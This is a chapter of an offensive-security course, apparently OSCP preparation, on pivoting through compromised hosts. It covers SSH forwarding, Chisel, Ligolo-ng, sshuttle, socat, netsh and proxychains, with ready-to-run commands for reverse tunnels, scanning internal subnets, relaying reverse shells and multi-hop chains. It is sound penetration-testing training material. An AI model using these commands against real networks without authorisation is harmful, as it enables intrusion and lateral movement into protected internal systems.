# 18. Pivoting, Tunneling & Port Forwarding

> In real engagements (and the OSCP exam), targets sit on internal networks
> reachable only through compromised hosts. Pivoting is how you get there.

---

## 18.1 Core Concepts

```
Attacker (Kali)          Compromised Host              Internal Target
  10.10.14.5  ───────────▶  10.10.10.100  ───────────▶  172.16.1.20
  (internet)                (dual-homed)                 (internal only)
```

| Term | Definition |
|------|-----------|
| **Port Forward** | Redirect a single port from one host to another |
| **Local Port Forward** | Bind a port on your machine → forwards to remote target through pivot |
| **Remote Port Forward** | Bind a port on the pivot → forwards back to your machine |
| **Dynamic Port Forward** | Create a SOCKS proxy through the pivot → route any traffic |
| **Tunneling** | Encapsulate traffic inside another protocol (SSH, HTTP, DNS) |
| **Pivoting** | Using a compromised host to attack hosts on other network segments |

---

## 18.2 SSH Port Forwarding

> The most reliable method when SSH is available on the pivot host.

### Local Port Forward

Forward a port on your Kali box through the pivot to an internal target.

```bash
# Syntax: ssh -L <local-port>:<target-ip>:<target-port> <user>@<pivot>
# 
# Access internal web server at 172.16.1.20:80 via localhost:8080

ssh -L 8080:172.16.1.20:80 user@10.10.10.100

# Now browse: http://127.0.0.1:8080 → reaches 172.16.1.20:80

# Forward multiple ports
ssh -L 8080:172.16.1.20:80 -L 4455:172.16.1.20:445 user@10.10.10.100

# Forward RDP to internal host
ssh -L 3389:172.16.1.20:3389 user@10.10.10.100
xfreerdp /v:127.0.0.1 /u:admin /p:password
```

### Remote (Reverse) Port Forward

The pivot connects back to your Kali and exposes an internal port.

```bash
# Run ON the pivot host (useful when inbound SSH is blocked):
# Syntax: ssh -R <kali-port>:<target-ip>:<target-port> <kali-user>@<kali-ip>

ssh -R 8080:172.16.1.20:80 kali@10.10.14.5

# Now on Kali: http://127.0.0.1:8080 → reaches 172.16.1.20:80

# Expose internal SMB back to Kali
ssh -R 4455:172.16.1.20:445 kali@10.10.14.5
```

### Dynamic Port Forward (SOCKS Proxy)

Route any tool through the pivot using a SOCKS proxy.

```bash
# Create SOCKS4/5 proxy on local port 1080
ssh -D 1080 user@10.10.10.100

# Use with proxychains
# Edit /etc/proxychains4.conf:
#   [ProxyList]
#   socks5 127.0.0.1 1080

proxychains nmap -sT -Pn 172.16.1.0/24 -p 80,445,3389
proxychains curl http://172.16.1.20
proxychains evil-winrm -i 172.16.1.20 -u admin -p password
```

### SSH Flags Cheat Sheet

```bash
ssh -f    # Background after authentication
ssh -N    # No command execution (port forwarding only)
ssh -T    # Disable pseudo-terminal allocation

# Typical forwarding command:
ssh -f -N -D 1080 user@10.10.10.100
# Backgrounds immediately, no shell, SOCKS proxy on 1080
```

---

## 18.3 Chisel

> **Best for**: When SSH isn't available. Single binary, works on Linux & Windows.

### Setup

```bash
# On Kali — download Chisel
# https://github.com/jpillora/chisel/releases

# Start Chisel server (on Kali)
chisel server --reverse --port 8000

# ---- Linux Pivot ----
# Upload chisel to pivot, then:
./chisel client 10.10.14.5:8000 R:socks
# Creates SOCKS5 proxy on Kali port 1080

# ---- Windows Pivot ----
.\chisel.exe client 10.10.14.5:8000 R:socks
```

### Port Forward (Specific Port)

```bash
# Kali: chisel server
chisel server --reverse --port 8000

# Pivot: forward specific port
# Forward Kali:8080 → internal 172.16.1.20:80
./chisel client 10.10.14.5:8000 R:8080:172.16.1.20:80

# Forward Kali:4455 → internal 172.16.1.20:445
./chisel client 10.10.14.5:8000 R:4455:172.16.1.20:445

# Multiple forwards
./chisel client 10.10.14.5:8000 R:8080:172.16.1.20:80 R:4455:172.16.1.20:445
```

### Using with Proxychains

```bash
# After SOCKS proxy is established:
# Edit /etc/proxychains4.conf → socks5 127.0.0.1 1080

proxychains nmap -sT -Pn 172.16.1.0/24
proxychains crackmapexec smb 172.16.1.0/24 -u user -p pass
```

---

## 18.4 Ligolo-ng

> **Best for**: Seamless pivoting — creates a TUN interface, no proxychains needed.

### Setup

```bash
# On Kali — start proxy (creates tun interface)
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up

# Start Ligolo proxy
./proxy -selfcert -laddr 0.0.0.0:11601

# On Pivot (agent) — Linux
./agent -connect 10.10.14.5:11601 -ignore-cert

# On Pivot (agent) — Windows
.\agent.exe -connect 10.10.14.5:11601 -ignore-cert
```

### Route Traffic

```bash
# In Ligolo proxy console:
# Select session
session

# Display network interfaces on pivot
ifconfig

# Start tunnel
start

# On Kali — add route to internal subnet
sudo ip route add 172.16.1.0/24 dev ligolo

# Now access internal hosts DIRECTLY — no proxychains!
nmap -sT -Pn 172.16.1.0/24
curl http://172.16.1.20
evil-winrm -i 172.16.1.20 -u admin -p password
crackmapexec smb 172.16.1.0/24 -u user -p pass
```

### Ligolo Listeners (Reverse Connections Through Pivot)

```bash
# In Ligolo proxy console:
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp

# Now internal hosts connecting to pivot:4444 reach Kali:4444
# Start nc listener on Kali: nc -lvnp 4444
# Trigger reverse shell on internal target → connects to pivot:4444 → Kali:4444
```

---

## 18.5 sshuttle

> **Best for**: Quick and easy — VPN-like experience over SSH. Linux only.

```bash
# Install
sudo apt install sshuttle

# Route all traffic to internal subnet through pivot
sshuttle -r user@10.10.10.100 172.16.1.0/24

# With SSH key
sshuttle -r user@10.10.10.100 172.16.1.0/24 --ssh-cmd "ssh -i id_rsa"

# Multiple subnets
sshuttle -r user@10.10.10.100 172.16.1.0/24 192.168.50.0/24

# Exclude specific hosts
sshuttle -r user@10.10.10.100 172.16.1.0/24 -x 172.16.1.1

# Now access internal hosts directly — no proxychains needed!
nmap -sT -Pn 172.16.1.20
curl http://172.16.1.20
```

---

## 18.6 socat

> **Best for**: Simple port forwarding on pivot — single binary, no dependencies.

```bash
# Forward local port 8080 to internal target 172.16.1.20:80
# Run on the pivot host:
socat TCP-LISTEN:8080,fork TCP:172.16.1.20:80

# Forward SMB
socat TCP-LISTEN:445,fork TCP:172.16.1.20:445

# From Kali, access:
curl http://10.10.10.100:8080     # → reaches 172.16.1.20:80
smbclient //10.10.10.100/share    # → reaches 172.16.1.20:445
```

```powershell
# Windows equivalent — using netsh
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.1.20

# Verify
netsh interface portproxy show all

# Remove
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

---

## 18.7 Proxychains Configuration

```bash
# /etc/proxychains4.conf

# Use quiet mode to reduce noise
quiet_mode

# Timeout settings (increase for slow pivots)
tcp_read_time_out 15000
tcp_connect_time_out 8000

# Choose proxy type:
# strict_chain   — all proxies must work (multi-hop)
# dynamic_chain  — skip dead proxies
# random_chain   — randomize proxy order
dynamic_chain

[ProxyList]
# Single pivot
socks5 127.0.0.1 1080

# Multi-hop (add multiple proxies)
# socks5 127.0.0.1 1080    # first pivot
# socks5 127.0.0.1 1081    # second pivot
```

### What Works Through Proxychains

| Works ✅ | Doesn't Work ❌ |
|----------|-----------------|
| `nmap -sT` (TCP connect) | `nmap -sS` (SYN scan — needs raw sockets) |
| `curl`, `wget` | ICMP ping |
| `crackmapexec` | UDP scans |
| `evil-winrm` | Most nmap host discovery |
| `smbclient` | |
| `impacket-*` tools | |
| SSH | |
| Web browsers (with proxy config) | |

---

## 18.8 Multi-Hop Pivoting

```
Kali ──▶ Pivot 1 ──▶ Pivot 2 ──▶ Final Target
10.10.14.5   10.10.10.100   172.16.1.20   192.168.50.10
                              (Subnet 2)    (Subnet 3)
```

### Method 1: SSH Double Hop

```bash
# Hop 1: SOCKS proxy through Pivot 1
ssh -f -N -D 1080 user@10.10.10.100

# Hop 2: SSH through Pivot 1 to Pivot 2, create another SOCKS
proxychains ssh -f -N -D 1081 user@172.16.1.20

# Update proxychains.conf for double-hop:
# strict_chain
# [ProxyList]
# socks5 127.0.0.1 1080
# socks5 127.0.0.1 1081

proxychains nmap -sT -Pn 192.168.50.0/24
```

### Method 2: Chisel Double Hop

```bash
# Kali: start Chisel server
chisel server --reverse --port 8000

# Pivot 1: connect back, create SOCKS
./chisel client 10.10.14.5:8000 R:1080:socks

# Pivot 1: also start a Chisel server
./chisel server --port 9000

# Pivot 2: connect to Pivot 1, create second SOCKS
proxychains ./chisel client 10.10.10.100:9000 R:1081:socks

# Or simpler: Pivot 2 connect directly to Kali through Pivot 1's SOCKS
```

### Method 3: Ligolo-ng Double Hop

```bash
# Kali: proxy + tun for first hop
./proxy -selfcert -laddr 0.0.0.0:11601
# Add agent from Pivot 1
# Add route: sudo ip route add 172.16.1.0/24 dev ligolo

# Start listener on Pivot 1 for second hop
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp

# Pivot 2: connect through Pivot 1
./agent -connect 172.16.1.20:11601 -ignore-cert

# Add second tunnel and route
sudo ip route add 192.168.50.0/24 dev ligolo
```

---

## 18.9 Pivoting Decision Tree

```mermaid
flowchart TD
    A[Need to reach internal network] --> B{SSH available on pivot?}
    B -->|Yes| C{Need to route all tools?}
    C -->|Single port| D[SSH Local Port Forward<br>ssh -L]
    C -->|Many ports/tools| E{Linux attacker?}
    E -->|Yes| F[sshuttle<br>VPN-like, easiest]
    E -->|No| G[SSH Dynamic Forward<br>ssh -D + proxychains]
    
    B -->|No| H{Can upload binary?}
    H -->|Yes| I{Need proxychains-free?}
    I -->|Yes| J[Ligolo-ng<br>TUN interface, seamless]
    I -->|No| K[Chisel<br>SOCKS proxy]
    
    H -->|No| L{Windows pivot?}
    L -->|Yes| M[netsh portproxy<br>Built-in, no upload]
    L -->|No| N[socat<br>or /dev/tcp bash redirect]
    
    style F fill:#2d5,stroke:#fff
    style J fill:#2d5,stroke:#fff
```

---

## 18.10 Lab Exercises

### Exercise 1: SSH Local Forward
```
1. Compromise external-facing host (10.10.10.X)
2. Discover internal web server on 172.16.1.X:80
3. Use SSH local forward to access web server from Kali
4. Enumerate and exploit the web application
```

### Exercise 2: Chisel SOCKS Proxy
```
1. Upload Chisel to compromised Linux host
2. Establish reverse SOCKS proxy
3. Use proxychains to nmap scan internal subnet
4. Identify and attack internal services
```

### Exercise 3: Full AD Chain with Pivot
```
1. Exploit external web server → initial shell
2. Pivot to internal network using Ligolo-ng
3. Enumerate AD from internal position
4. Kerberoast → lateral movement → Domain Admin
```

---

## Examples

| File | Description |
|------|-------------|
| [examples/pivoting-cheatsheet.md](examples/pivoting-cheatsheet.md) | Quick-reference pivoting commands |

---

**← Previous: [17-active-directory-attacks](../17-active-directory-attacks/README.md)**
**→ Next: [19-client-side-and-evasion](../19-client-side-and-evasion/README.md)**
